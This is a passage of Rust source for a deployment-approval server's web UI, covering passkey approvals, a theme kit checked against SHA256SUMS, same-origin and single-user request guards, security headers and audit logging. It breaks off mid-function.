//! The web UI (design §4.8, with the passkey ceremonies), served on its own socket
//! behind nginx and the shared sign-in. It follows the sign-in contract:
//!
//! - G2: its own socket, reachable only by nginx's group;
//! - G3: exactly one `Remote-User` (set by nginx from Authelia), equal to the approver;
//! - G1: every POST is `Sec-Fetch-Site: same-origin` with an exact `Origin`; GETs from
//!   other sites are refused too, except plain navigation (following a link to a page);
//! - G4: it sends its own CSP, allowing its own script and passkeys for itself;
//! - G5: `GET`/`HEAD /healthz` answers without a user; G8: nothing is cached.
//!
//! Every change needs a passkey touch: approve, reject, and registering a passkey (the first
//! one also needs a one-time code from the CLI, so a stolen sign-in alone can't add a key).
//! The look is DESIGN.md's "Signal Box", ported from design/directions/token.html.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::fmt::Write as _;
use std::io::Read as _;
use std::path::Path;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use anyhow::{Context, ensure};

use axum::extract::{Path as UrlPath, Query, Request, State};
use axum::http::{HeaderMap, HeaderValue, Method, StatusCode, header};
use axum::middleware::{self, Next};
use axum::response::{Html, IntoResponse, Response};
use axum::routing::{get, post};
use axum::{Json, Router};
use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD;
use gshank_core::time::now_ms;
use gshank_receive::passkey::{self, Assertion};
use gshank_statement::{Deploy, Statement};
use serde::Deserialize;
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

use crate::api::{AppState, FIRST_KEY_CODE_TTL};
use crate::build::Changes;
use crate::config::{ThemeNames, WebConfig};
use crate::db;
use crate::deploy;
use crate::webauthn_reg;

#[path = "web_mesh.rs"]
mod web_mesh;
use crate::worker::Queued;

/// The built-in plain look (assets/plain.*): the tokens app.css uses and the page's shell, on
/// system fonts, with its own theme switch. A theme kit ([`Kit`]) replaces it.
const PLAIN_CSS: &str = include_str!("../assets/plain.css");
const PLAIN_JS: &str = include_str!("../assets/plain.js");
/// Greenshank's own styles on top of either look, using only the tokens both define.
const CSS: &str = include_str!("../assets/app.css");
const JS: &str = include_str!("../assets/app.js");
/// The plain look's icon, for the top bar and the tab.
const ICON: &str = include_str!("../assets/icon.svg");
/// A fingerprint of the built-in static files, put on their links (`?v=`) so the browser can
/// keep them for a year and still fetch the new ones after an upgrade.
static ASSET_V: std::sync::LazyLock<String> = std::sync::LazyLock::new(|| fingerprint([PLAIN_CSS, PLAIN_JS, CSS, JS, ICON].iter().map(|p| p.as_bytes())));

fn fingerprint<'a>(parts: impl Iterator<Item = &'a [u8]>) -> String {
    let mut h = blake3::Hasher::new();
    for part in parts {
        h.update(&(part.len() as u64).to_le_bytes()).update(part);
    }
    h.finalize().to_hex()[..12].to_string()
}

/// The largest kit file read (the house kit's biggest, its stylesheet, is under 64 KiB).
const KIT_FILE_MAX: u64 = 1 << 20;

/// A theme kit, read once at start from `[web] theme_dir` and served from memory under
/// `/theme/` (docs/open-source-untie.md, "The theme kit at runtime"): `kit.css`, the pre-paint
/// `kit-theme.js` (in `<head>`, no defer), the deferred `kit.js` (the top bar's switcher and
/// theme switch), and the `fonts/*.woff2` and `birds/*.svg` the stylesheet links relative to
/// itself. The deploy that fills the folder pins its files; the server checks only that they
/// are there and are plain files.
#[derive(Debug)]
pub struct Kit {
    css: String,
    theme_js: String,
    js: String,
    fonts: Vec<(String, Vec<u8>)>,
    birds: Vec<(String, Vec<u8>)>,
    /// The kit's own fingerprint, for its links.
    v: String,
}

impl Kit {
    pub fn load(dir: &Path) -> anyhow::Result<Kit> {
        let read = |rel: &str| -> anyhow::Result<Vec<u8>> {
            let p = dir.join(rel);
            let m = std::fs::symlink_metadata(&p).with_context(|| format!("[web] theme_dir: {} is missing", p.display()))?;
            ensure!(m.is_file(), "[web] theme_dir: {} is not a plain file", p.display());
            ensure!(m.len() <= KIT_FILE_MAX, "[web] theme_dir: {} is over {KIT_FILE_MAX} bytes", p.display());
            std::fs::read(&p).with_context(|| format!("[web] theme_dir: reading {}", p.display()))
        };
        let text = |rel: &str| -> anyhow::Result<String> { String::from_utf8(read(rel)?).with_context(|| format!("[web] theme_dir: {rel} is not UTF-8")) };
        let folder = |sub: &str, ext: &str| -> anyhow::Result<Vec<(String, Vec<u8>)>> {
            let p = dir.join(sub);
            let m = std::fs::symlink_metadata(&p).with_context(|| format!("[web] theme_dir: {} is missing", p.display()))?;
            ensure!(m.is_dir(), "[web] theme_dir: {} is not a folder", p.display());
            let mut out = Vec::new();
            for e in std::fs::read_dir(&p)? {
                let name = e?.file_name().into_string().map_err(|n| anyhow::anyhow!("[web] theme_dir: {sub}/{n:?} is not UTF-8"))?;
                // Licence files and the like sit beside the fonts; only the served kind is read.
                if kit_name_ok(&name, ext) {
                    out.push((name.clone(), read(&format!("{sub}/{name}"))?));
                }
            }
            out.sort();
            Ok(out)
        };
        let (css, theme_js, js) = (text("kit.css")?, text("kit-theme.js")?, text("kit.js")?);
        let (fonts, birds) = (folder("fonts", ".woff2")?, folder("birds", ".svg")?);
        ensure!(birds.iter().any(|(n, _)| n == "greenshank.svg"), "[web] theme_dir: {} is missing", dir.join("birds/greenshank.svg").display());
        Ok(Kit::assemble(css, theme_js, js, fonts, birds))
    }

    /// A shared kit's `kit/` folder: every file its `SHA256SUMS` lists is read and checked,
    /// within its limits, and the whole set is used or none of it. Its stylesheet and two
    /// scripts are found under the names `[web] theme_names` gives, then `fonts/*.woff2` and
    /// `birds/*.svg` (with `greenshank.svg`); other files it lists, such as licence texts, are
    /// checked and not served.
    pub fn load_house(kit: &Path, names: &ThemeNames) -> anyhow::Result<Kit> {
        let m = std::fs::symlink_metadata(kit).with_context(|| format!("{} is missing", kit.display()))?;
        ensure!(m.is_dir(), "{} is not a folder", kit.display());
        let read = |rel: &str| -> anyhow::Result<Vec<u8>> {
            let p = kit.join(rel);
            let m = std::fs::symlink_metadata(&p).with_context(|| format!("{} is missing", p.display()))?;
            ensure!(m.is_file(), "{} is not a plain file", p.display());
            ensure!(m.len() <= KIT_FILE_MAX, "{} is over {KIT_FILE_MAX} bytes", p.display());
            let b = std::fs::read(&p).with_context(|| format!("reading {}", p.display()))?;
            ensure!(b.len() as u64 <= KIT_FILE_MAX, "{} is over {KIT_FILE_MAX} bytes", p.display());
            Ok(b)
        };
        let sums = String::from_utf8(read("SHA256SUMS")?).context("SHA256SUMS is not UTF-8")?;
        let (mut files, mut total) = (BTreeMap::<String, Vec<u8>>::new(), 0u64);
        for (i, line) in sums.lines().enumerate() {
            let (sum, path) = line.split_once("  ").with_context(|| format!("SHA256SUMS line {} is not `<sum>  <path>`", i + 1))?;
            ensure!(sum.len() == 64 && sum.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f')), "SHA256SUMS line {}: not a lowercase sha256", i + 1);
            ensure!(house_path_ok(path), "SHA256SUMS line {}: the path {path:?} is not allowed", i + 1);
            ensure!(files.len() < HOUSE_KIT_FILES, "SHA256SUMS lists more than {HOUSE_KIT_FILES} files");
            let b = read(path)?;
            total += b.len() as u64;
            ensure!(total <= HOUSE_KIT_TOTAL, "the kit is over {HOUSE_KIT_TOTAL} bytes");
            ensure!(hex(&Sha256::digest(&b)) == sum, "{path} doesn't match its sum in SHA256SUMS");
            ensure!(files.insert(path.to_string(), b).is_none(), "SHA256SUMS lists {path} twice");
        }
        let mut take = |name: &str| -> anyhow::Result<String> {
            let b = files.remove(name).with_context(|| format!("SHA256SUMS doesn't list {name} (named by [web] theme_names)"))?;
            String::from_utf8(b).with_context(|| format!("{name} is not UTF-8"))
        };
        let (css, theme_js, js) = (take(&names.css)?, take(&names.before_paint)?, take(&names.js)?);
        let pick = |sub: &str, ext: &str| -> Vec<(String, Vec<u8>)> {
            files.iter().filter_map(|(p, b)| p.strip_prefix(sub).filter(|n| kit_name_ok(n, ext)).map(|n| (n.to_string(), b.clone()))).collect()
        };
        let (fonts, birds) = (pick("fonts/", ".woff2"), pick("birds/", ".svg"));
        ensure!(birds.iter().any(|(n, _)| n == "greenshank.svg"), "SHA256SUMS doesn't list birds/greenshank.svg");
        Ok(Kit::assemble(css, theme_js, js, fonts, birds))
    }

    fn assemble(css: String, theme_js: String, js: String, fonts: Vec<(String, Vec<u8>)>, birds: Vec<(String, Vec<u8>)>) -> Kit {
        let v = fingerprint([css.as_bytes(), theme_js.as_bytes(), js.as_bytes()].into_iter().chain(fonts.iter().chain(&birds).flat_map(|(n, b)| [n.as_bytes(), b.as_slice()])));
        // Its font and bird links carry the fingerprint too, so a new kit is fetched although
        // the old one is kept for a year.
        let css = css.replace(".woff2\")", &format!(".woff2?v={v}\")")).replace(".svg)", &format!(".svg?v={v})"));
        Kit { css, theme_js, js, fonts, birds, v }
    }

    fn bird(&self) -> &[u8] {
        self.birds.iter().find(|(n, _)| n == "greenshank.svg").map_or(&[][..], |(_, b)| b)
    }
}

/// A shared kit's limits: files listed, and bytes in all.
const HOUSE_KIT_FILES: usize = 200;
const HOUSE_KIT_TOTAL: u64 = 8 << 20;

/// A path a shared kit's `SHA256SUMS` may list: `A-Z a-z 0-9 . _ - /`, relative, and no part
/// empty, `..`, or starting with `.` or `-`. `[web] theme_names` are held to it too.
pub(crate) fn house_path_ok(p: &str) -> bool {
    p.len() <= 200
        && p.bytes().all(|b| b.is_ascii_alphanumeric() || b"._-/".contains(&b))
        && p.split('/').all(|part| !part.is_empty() && !part.starts_with('.') && !part.starts_with('-'))
}

/// A shared kit followed on each request (`[web] house_kit`): `current` is read with readlink
/// and, when its text changes, the release it names is loaded through the resolved path, so
/// one load never mixes two releases. Each release is loaded once and kept for the server's
/// life (a few hundred KiB each; a deploy is days apart), so going back to one costs nothing.
#[derive(Debug)]
struct HouseKit {
    dir: std::path::PathBuf,
    names: ThemeNames,
    seen: Mutex<HouseSeen>,
}

#[derive(Debug, Default)]
struct HouseSeen {
    /// The link text last acted on (or the error reading it), so each change is loaded, and
    /// each failure logged, once.
    link: Option<String>,
    /// The set in use: the last one that passed. None until one has, then `theme_dir`'s is used.
    kit: Option<&'static Kit>,
    loaded: HashMap<String, &'static Kit>,
    /// When the link's set last failed, and why: it is tried again after `HOUSE_KIT_RETRY`.
    failed: Option<(Instant, String)>,
}

/// How long a set that failed is left before it is read again.
const HOUSE_KIT_RETRY: Duration = Duration::from_secs(60);

impl HouseKit {
    fn now(&self) -> Option<&'static Kit> {
        // Held across the read, so a request that read an older link can't switch back after one
        // that read the newer.
        let mut seen = self.seen.lock().unwrap_or_else(|e| e.into_inner());
        let link = std::fs::read_link(self.dir.join("current")).map_err(|e| e.to_string()).and_then(|t| {
            let t = t.to_str().map(str::to_string).ok_or("its link is not UTF-8")?;
            match t.strip_prefix("releases/") {
                // The receiver's own rule for a release folder's name.
                Some(n) if gshank_receive::helper::plain_folder(n) => Ok(t),
                _ => Err(format!("its link {t:?} isn't releases/<name>")),
            }
        });
        let key = match &link {
            Ok(t) => t.clone(),
            Err(e) => format!("error: {e}"),
        };
        // A link already acted on: its set, or after a failure the kit before it, until a minute
        // has passed; then a failed load is tried again (a passing read error), logged only if
        // its reason changed.
        let again = seen.link.as_deref() == Some(key.as_str());
        if again && seen.failed.as_ref().is_none_or(|(at, _)| at.elapsed() < HOUSE_KIT_RETRY) {
            return seen.kit;
        }
        let said = if again { seen.failed.take().map(|(_, e)| e) } else { None };
        seen.link = Some(key);
        seen.failed = None;
        let what = format!("[web] house_kit {}", self.dir.join("current").display());
        let err = match link {
            Err(e) => Some(e),
            Ok(t) => match seen.loaded.get(&t).copied() {
                Some(k) => {
                    seen.kit = Some(k);
                    None
                }
                None => match Kit::load_house(&self.dir.join(&t).join("kit"), &self.names) {
                    Ok(k) => {
                        let k: &'static Kit = Box::leak(Box::new(k));
                        seen.loaded.insert(t.clone(), k);
                        seen.kit = Some(k);
                        eprintln!("gshank-server: {what} -> {t}: serving its kit");
                        None
                    }
                    Err(e) => Some(format!("-> {t}: {e:#}")),
                },
            },
        };
        if let Some(e) = err {
            if said.as_deref() != Some(e.as_str()) {
                eprintln!("gshank-server: {what} {e}; {}", keeping(seen.kit));
            }
            seen.failed = Some((Instant::now(), e));
        }
        seen.kit
    }
}

/// `[web] house_kit`, followed under `[web] theme_names`; None when unset.
fn house_kit(cfg: &WebConfig) -> Option<Arc<HouseKit>> {
    cfg.house_kit.clone().map(|dir| Arc::new(HouseKit { dir, names: cfg.theme_names.clone(), seen: Mutex::default() }))
}

fn keeping(k: Option<&Kit>) -> &'static str {
    if k.is_some() { "the kit before it stays" } else { "theme_dir's kit stays (or the plain look)" }
}

/// A file name the kit may serve: letters, digits, `-`, `_` and `.`, not starting with a dot,
/// ending in `ext`.
fn kit_name_ok(name: &str, ext: &str) -> bool {
    name.len() <= 100 && name.ends_with(ext) && !name.starts_with('.') && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b))
}

/// `/theme/fonts/{name}` and `/theme/birds/{name}`: one of the kit's, else not found.
async fn kit_font(State(w): State<Web>, UrlPath(name): UrlPath<String>) -> Response {
    match w.kit().and_then(|k| k.fonts.iter().find(|(n, _)| *n == name)) {
        Some((_, b)) => ([(header::CONTENT_TYPE, "font/woff2")], b.clone()).into_response(),
        None => StatusCode::NOT_FOUND.into_response(),
    }
}

async fn kit_bird(State(w): State<Web>, UrlPath(name): UrlPath<String>) -> Response {
    match w.kit().and_then(|k| k.birds.iter().find(|(n, _)| *n == name)) {
        Some((_, b)) => ([(header::CONTENT_TYPE, "image/svg+xml")], b.clone()).into_response(),
        None => StatusCode::NOT_FOUND.into_response(),
    }
}

/// `/theme/kit.css`, `/theme/kit-theme.js` and `/theme/kit.js`; not found with no kit.
async fn kit_file(State(w): State<Web>, UrlPath(name): UrlPath<String>) -> Response {
    let Some(k) = w.kit() else { return StatusCode::NOT_FOUND.into_response() };
    match name.as_str() {
        "kit.css" => ([(header::CONTENT_TYPE, "text/css; charset=utf-8")], k.css.clone()).into_response(),
        "kit-theme.js" => ([(header::CONTENT_TYPE, "text/javascript; charset=utf-8")], k.theme_js.clone()).into_response(),
        "kit.js" => ([(header::CONTENT_TYPE, "text/javascript; charset=utf-8")], k.js.clone()).into_response(),
        "apps.js" => house_apps(State(w.clone())).await,
        _ => StatusCode::NOT_FOUND.into_response(),
    }
}

/// The tab's and top bar's icon: the kit's bird, else the plain look's.
async fn favicon(State(w): State<Web>) -> Response {
    let body = w.kit().map_or(ICON.as_bytes().to_vec(), |k| k.bird().to_vec());
    ([(header::CONTENT_TYPE, "image/svg+xml")], body).into_response()
}

/// This server's host name, capitalised, for the page's foot ("on Build1").
static HOST: std::sync::LazyLock<String> = std::sync::LazyLock::new(|| {
    let h = std::fs::read_to_string("/proc/sys/kernel/hostname").unwrap_or_default();
    let h = h.trim().split('.').next().unwrap_or("").to_string();
    if h.is_empty() { "this host".into() } else { capital(&h) }
});
/// Pending passkey registrations live this long, and at most this many at once.
// Ten minutes: a security key's PIN and touch dialogs can take a while.
const REGISTRATION_TTL: Duration = Duration::from_secs(600);
const MAX_REGISTRATIONS: usize = 16;
/// An approval page asks the target for its state at most this often per deployment.
const STATUS_EVERY: Duration = Duration::from_secs(15);

/// Deployment → (when its statement was checked against the machine, the error if any).
type Checked = Arc<Mutex<HashMap<i64, (Instant, Option<String>)>>>;
/// (deployment, live commit) → the release's changes.
type ChangesCache = Arc<Mutex<HashMap<(i64, Option<String>), Changes>>>;
/// Env name → (when its status report was last asked from the machine, the whole status it
/// gave and when it was received, if any).
type StatusCache = Arc<Mutex<HashMap<String, (Instant, Option<(Value, i64)>)>>>;

impl Web {
    /// The kit to serve now: the shared kit's last good set, else `theme_dir`'s, else none.
    fn kit(&self) -> Option<&'static Kit> {
        self.house.as_ref().and_then(|h| h.now()).or(self.theme)
    }
}

#[derive(Clone)]
struct Web {
    app: AppState,
    cfg: WebConfig,
    /// `theme_dir`'s kit, read once at start; None for the plain look.
    theme: Option<&'static Kit>,
    /// `house_kit`'s, followed on each request; it wins once a set of it has passed.
    house: Option<Arc<HouseKit>>,
    rp_id: String,
    /// Registration challenge (base64url) → (text it is the hash of, when made).
    registrations: Arc<Mutex<HashMap<String, (String, Instant)>>>,
    /// Deployment → when its statement was last checked against the target, and the error
    /// if that check failed (remembered too, so a failing machine isn't asked on every load).
    checked: Checked,
    /// Deployments whose statement or changes are being worked out right now.
    busy: Arc<Mutex<std::collections::HashSet<(i64, &'static str)>>>,
    /// (deployment, live commit) → its release changes, worked out by the fetch user.
    changes: ChangesCache,
    /// At most this many calls to machines at once from the web page.
    ssh: Arc<tokio::sync::Semaphore>,
    /// Env name → (when its status report was last asked from the machine, the whole status
    /// it gave and when it was received, if any): a machine that can't be reached isn't asked
    /// again on every load.
    status: StatusCache,
    /// Wrong one-time codes since the last one was made.
    code_misses: Arc<Mutex<u32>>,
    /// Prepared locks and unlocks waiting for a passkey touch: id → what to send.
    pending: Arc<Mutex<HashMap<String, PendingLock>>>,
    /// Passkeys made on a desktop, waiting for the phone's approval (docs/passkey-add.md).
    pending_keys: Arc<Mutex<HashMap<String, PendingKey>>>,
    /// Remove-key nonces given out with the Passkeys page → when (one use, REGISTRATION_TTL).
    removals: Arc<Mutex<HashMap<String, Instant>>>,
    /// Each root step's script as its approval page shows it, by step: the step's commit and
    /// the last one sent before it never change, so neither does this. Failures aren't kept.
    scripts: Arc<Mutex<HashMap<i64, Changes>>>,
    /// `gshank-server demo`: every page says so, and the approval page shows no live Approve.
    demo: bool,
}

/// A new passkey waiting for a touch of one the approver already has, from any device.
#[derive(Clone)]
struct PendingKey {
    credential_id: String,
    pinned: String,
    name: String,
    /// The `greenshank-addkey/1` text the touch signs.
    statement: String,
    made: Instant,
    made_ms: u64,
    by: String,
    /// Once approved: the touch, kept to send again while the text is fresh, and each
    /// machine's answer.
    approval: Option<serde_json::Value>,
    results: Vec<(String, bool, String)>,
}

/// How long a pending passkey waits: its add-key text's own window.
const PENDING_KEY_TTL: Duration = Duration::from_secs(3600);

/// A lock or unlock statement prepared for the approver to sign.
#[derive(Clone)]
struct PendingLock {
    env: String,
    host: String,
    /// "lock" or "unlock": the receiver's command.
    command: &'static str,
    statement: String,
    made: Instant,
}

/// A prepared lock or unlock must be signed within this long.
const PENDING_TTL: Duration = Duration::from_secs(600);

/// Mark `(id, what)` busy for as long as the guard lives; `None` if it already is.
struct Busy(Arc<Mutex<std::collections::HashSet<(i64, &'static str)>>>, (i64, &'static str));

impl Busy {
    fn take(set: &Arc<Mutex<std::collections::HashSet<(i64, &'static str)>>>, key: (i64, &'static str)) -> Option<Busy> {
        set.lock().unwrap_or_else(|e| e.into_inner()).insert(key).then(|| Busy(set.clone(), key))
    }
}

impl Drop for Busy {
    fn drop(&mut self) {
        self.0.lock().unwrap_or_else(|e| e.into_inner()).remove(&self.1);
    }
}

pub fn gid_of(group: &str) -> Option<u32> {
    let text = std::fs::read_to_string("/etc/group").ok()?;
    text.lines().find_map(|l| {
        let f: Vec<&str> = l.split(':').collect();
        (f.first() == Some(&group)).then(|| f.get(2)?.parse().ok()).flatten()
    })
}

/// The web page's routes. Fails only on a theme kit that can't be read, naming the file.
pub fn router(app: AppState, cfg: WebConfig) -> anyhow::Result<Router> {
    build_router(app, cfg, false)
}

/// The same routes for `gshank-server demo` (demo.rs): a "Demo" bar on every page, and an
/// approval page that says approving is off. demo.rs sets the sign-in user and refuses every
/// change before a request gets here.
pub fn demo_router(app: AppState, cfg: WebConfig) -> anyhow::Result<Router> {
    build_router(app, cfg, true)
}

fn build_router(app: AppState, cfg: WebConfig, demo: bool) -> anyhow::Result<Router> {
    let rp_id = passkey::rp_id(&cfg.origin).map(str::to_string).unwrap_or_default();
    // Read once for the server's life, so it is kept for good.
    let theme = match &cfg.theme_dir {
        Some(d) => Some(&*Box::leak(Box::new(Kit::load(d)?))),
        None => None,
    };
    let house = house_kit(&cfg);
    if let Some(h) = &house {
        h.now(); // read it at start, so its first log line comes then and not on a page
    }
    let w = Web {
        app,
        cfg,
        theme,
        house,
        rp_id,
        registrations: Arc::new(Mutex::new(HashMap::new())),
        checked: Arc::new(Mutex::new(HashMap::new())),
        busy: Arc::new(Mutex::new(std::collections::HashSet::new())),
        changes: Arc::new(Mutex::new(HashMap::new())),
        ssh: Arc::new(tokio::sync::Semaphore::new(2)),
        status: Arc::new(Mutex::new(HashMap::new())),
        code_misses: Arc::new(Mutex::new(0)),
        pending: Arc::new(Mutex::new(HashMap::new())),
        pending_keys: Arc::new(Mutex::new(HashMap::new())),
        removals: Arc::new(Mutex::new(HashMap::new())),
        scripts: Arc::new(Mutex::new(HashMap::new())),
        demo,
    };
    Ok(Router::new()
        .route("/", get(overview))
        .route("/deploys", get(deploys_page))
        .route("/builds", get(builds_page))
        .route("/b/{id}", get(build_page))
        .route("/b/{id}/log", get(build_log))
        .route("/b/{id}/file/{*path}", get(build_file))
        .route("/b/{id}/zip", get(build_zip))
        .route("/d/{id}", get(approve_page))
        .route("/d/{id}/state", get(deploy_state))
        .route("/d/{id}/approve", post(approve))
        .route("/d/{id}/reject", post(reject))
        .route("/d/{id}/cancel", post(cancel_deploy))
        .route("/r/{id}", get(root_step_page))
        .route("/r/{id}/view", get(root_step_view))
        .route("/r/{id}/state", get(root_step_state))
        .route("/r/{id}/approve", post(approve_root_step))
        .route("/r/{id}/reject", post(reject_root_step))
        .route("/r/{id}/done", post(root_step_done))
        .route("/passkeys", get(passkeys_page).post(register))
        .route("/passkeys/code", post(check_code))
        .route("/passkeys/{id}/remove", post(remove_key))
        .route("/passkeys/test", post(test_key))
        .route("/passkeys/pending", post(pending_key))
        .route("/passkeys/challenge", get(passkeys_challenge))
        .route("/passkeys/p/{id}", get(pending_key_page))
        .route("/passkeys/p/{id}/state", get(pending_key_state))
        .route("/passkeys/p/{id}/approve", post(approve_key))
        .route("/mesh", get(web_mesh::mesh_home))
        .route("/mesh/state", get(web_mesh::mesh_hold_state))
        .route("/mesh/clear-hold", post(web_mesh::clear_hold))
        .route("/m/{id}", get(web_mesh::mesh_page))
        .route("/m/{id}/state", get(web_mesh::mesh_state))
        .route("/m/{id}/approve", post(web_mesh::approve_mesh))
        .route("/m/{id}/reject", post(web_mesh::reject_mesh))
        .route("/locks", get(locks_page))
        .route("/locks/prepare", post(prepare_lock))
        .route("/locks/{pid}/apply", post(apply_lock))
        .route("/theme/{name}", get(kit_file))
        .route("/theme/fonts/{name}", get(kit_font))
        .route("/theme/birds/{name}", get(kit_bird))
        .route("/static/plain.css", get(|| async { ([(header::CONTENT_TYPE, "text/css; charset=utf-8")], PLAIN_CSS) }))
        .route("/static/plain.js", get(|| async { ([(header::CONTENT_TYPE, "text/javascript; charset=utf-8")], PLAIN_JS) }))
        .route("/static/app.css", get(|| async { ([(header::CONTENT_TYPE, "text/css; charset=utf-8")], CSS) }))
        .route("/static/app.js", get(|| async { ([(header::CONTENT_TYPE, "text/javascript; charset=utf-8")], JS) }))
        .route("/static/favicon.svg", get(favicon))
        // Browsers ask for this before reading the page's own icon link.
        .route("/favicon.ico", get(favicon))
        .route("/healthz", get(|| async { "ok" }))
        .fallback(not_found)
        .layer(middleware::from_fn_with_state(w.clone(), guard))
        .with_state(w))
}

/// What a handler adds to its audit row: what was decided, and on what.
#[derive(Clone)]
struct Note(String);

fn noted(mut r: Response, note: impl Into<String>) -> Response {
    r.extensions_mut().insert(Note(note.into()));
    r
}

/// Is a GET acceptable from where it came? Same-origin, typed in, or a plain link-follow to
/// a page. Not an image, script or fetch from another app on the same site.
fn get_allowed(h: &HeaderMap) -> bool {
    let v = |k: &str| h.get(k).and_then(|v| v.to_str().ok());
    match v("sec-fetch-site") {
        None | Some("same-origin") | Some("none") => true,
        Some(_) => v("sec-fetch-mode") == Some("navigate") && v("sec-fetch-dest") == Some("document"),
    }
}

/// The contract's checks, security headers on every answer, and an audit row per request
/// from the signed-in approver (refusals of nobody aren't recorded: anyone on the LAN could
/// otherwise fill the log).
async fn guard(State(w): State<Web>, req: Request, next: Next) -> Response {
    let path = req.uri().path().to_string();
    let method = req.method().clone();
    let users: Vec<&str> = req.headers().get_all("remote-user").iter().filter_map(|v| v.to_str().ok()).collect();
    let user = if users.len() == 1 { users[0].to_string() } else { String::new() };
    let is_read = method == Method::GET || method == Method::HEAD;
    let mut resp = if is_read && path == "/healthz" {
        next.run(req).await
    } else if user.is_empty() || user != w.cfg.approver {
        // G3: exactly one user, the approver, as verified by the sign-in.
        plain(StatusCode::FORBIDDEN, "This page is only for Greenshank's approver.")
    } else if !is_read && !same_origin(req.headers(), &w.cfg.origin) {
        // G1: a change must come from this page itself, not another site or app.
        plain(StatusCode::FORBIDDEN, "Changes must come from Greenshank's own page.")
    } else if is_read && !get_allowed(req.headers()) {
        plain(StatusCode::FORBIDDEN, "Open Greenshank directly, not from inside another page.")
    } else {
        next.run(req).await
    };
    let ok = resp.status().is_success();
    let h = resp.headers_mut();
    for (k, v) in [
        (
            "content-security-policy",
            "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; connect-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'; require-trusted-types-for 'script'; trusted-types 'none'",
        ),
        ("cross-origin-opener-policy", "same-origin"),
        ("cross-origin-resource-policy", "same-origin"),
        ("permissions-policy", "publickey-credentials-get=(self), publickey-credentials-create=(self)"),
        ("cache-control", "no-store"),
        ("x-content-type-options", "nosniff"),
        // Not no-referrer: with it, browsers send `Origin: null` on a plain form post (the
        // cancel button), which G1 then refuses. same-origin still sends nothing elsewhere.
        ("referrer-policy", "same-origin"),
    ] {
        h.insert(k, HeaderValue::from_static(v));
    }
    // Static files are the same for everyone and fingerprinted in their links: keep them.
    // Pages stay no-store (they carry one-time challenges); so do refusals.
    if is_read && ok && path.starts_with("/static/") {
        h.insert("cache-control", HeaderValue::from_static("private, max-age=31536000, immutable"));
    }
    let quiet = is_read && (path.starts_with("/static/") || path == "/healthz" || path == "/favicon.ico");
    if !quiet && !user.is_empty() {
        let status = resp.status().as_u16();
        let actor = format!("web:{user}");
        let action = format!("{method} {path}");
        let detail = resp.extensions().get::<Note>().map(|n| n.0.clone()).unwrap_or_default();
        let _ = w.app.blocking(move |c| db::audit(c, now_ms(), &actor, "web", &action, &detail, status)).await;
    }
    resp
}

fn same_origin(h: &HeaderMap, origin: &str) -> bool {
    let site = h.get("sec-fetch-site").and_then(|v| v.to_str().ok());
    let o = h.get(header::ORIGIN).and_then(|v| v.to_str().ok());
    site == Some("same-origin") && o == Some(origin)
}

fn plain(code: StatusCode, msg: &str) -> Response {
    (code, [(header::CONTENT_TYPE, "text/plain; charset=utf-8")], msg.to_string()).into_response()
}

/// A refusal for the page's script to show, in plain words, with the reason for the audit.
fn jerr(code: StatusCode, msg: impl Into<String>) -> Response {
    let msg = msg.into();
    noted((code, Json(json!({ "error": msg.clone() }))).into_response(), format!("refused: {msg}"))
}

/// The passkey checker's reasons, in words for the approver.
fn plain_reason(e: &str) -> String {
    if e.contains("different statement") || e.contains("challenge") {
        "your passkey signed something else; reload the page and try again".into()
    } else if e.contains("does not match any pinned") || e.contains("isn't registered") {
        "that passkey isn't one Greenshank knows".into()
    } else if e.contains("present and verified") {
        "the passkey didn't confirm it was you (fingerprint, face or PIN)".into()
    } else if e.contains("not webauthn.get") || e.contains("type is") {
        "that wasn't an approval from this page".into()
    } else {
        e.to_string()
    }
}

// --- HTML helpers -------------------------------------------------------------------

fn esc(s: &str) -> String {
    let mut o = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '&' => o.push_str("&amp;"),
            '<' => o.push_str("&lt;"),
            '>' => o.push_str("&gt;"),
            '"' => o.push_str("&quot;"),
            '\'' => o.push_str("&#39;"),
            '\n' | '\t' => o.push(c),
            // Control and invisible format characters: dropped (the shared list).
            c if gshank_core::text::is_invisible(c) => {}
            c => o.push(c),
        }
    }
    o
}

fn time(ms: i64) -> String {
    let utc = gshank_core::time::rfc3339(ms.max(0) as u64);
    format!("<time class=\"num\" datetime=\"{utc}\" data-ms=\"{ms}\">{} UTC</time>", &utc[11..16])
}

/// A day, such as "5 Oct" (UTC here; app.js shows it in local time).
fn date(ms: i64) -> String {
    let utc = gshank_core::time::rfc3339(ms.max(0) as u64);
    let month = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
    let m = utc[5..7].parse::<usize>().ok().and_then(|m| month.get(m.wrapping_sub(1))).copied().unwrap_or("");
    let d = utc[8..10].trim_start_matches('0');
    format!("<time class=\"num\" datetime=\"{utc}\" data-ms=\"{ms}\" data-day>{d} {m}</time>")
}

/// A state as the house's badge: good, warn and bad in their colours, `quiet` in the neutral
/// grey (the house badges carry no icon, so `_icon` is no longer drawn).
fn status(kind: &str, _icon: &str, text: &str) -> String {
    let tone = match kind {
        "good" => "house-good",
        "warn" => "house-warn",
        "bad" => "house-bad",
        _ => "house-neutral",
    };
    format!("<span class=\"status {kind} house-badge {tone}\">{}</span>", esc(text))
}

fn mono(s: &str) -> String {
    // A short name such as a release (r1-20261029) stays on one line; a phone would break it at the hyphen.
    let nobr = if s.len() <= 24 && !s.contains(' ') { " nobr" } else { "" };
    format!("<span class=\"mono{nobr}\">{}</span>", esc(s))
}

fn number_word(n: usize) -> String {
    ["No", "One", "Two", "Three", "Four", "Five", "Six", "Seven", "Eight", "Nine"].get(n).map(|s| s.to_string()).unwrap_or_else(|| n.to_string())
}

/// The project an approval is for, first and large on its page.
fn ap_for(project: &str) -> String {
    format!("<p class=\"ap-for\">{}</p>", esc(&capital(project)))
}

/// What the release or script does, in the asking project's own sentence: "Web says: …".
/// Greenshank doesn't check it, so it is labelled as the project's words. An older CLI gives
/// none: then that is said, in amber.
fn says(project: &str, why: Option<&str>) -> String {
    let p = esc(&capital(project));
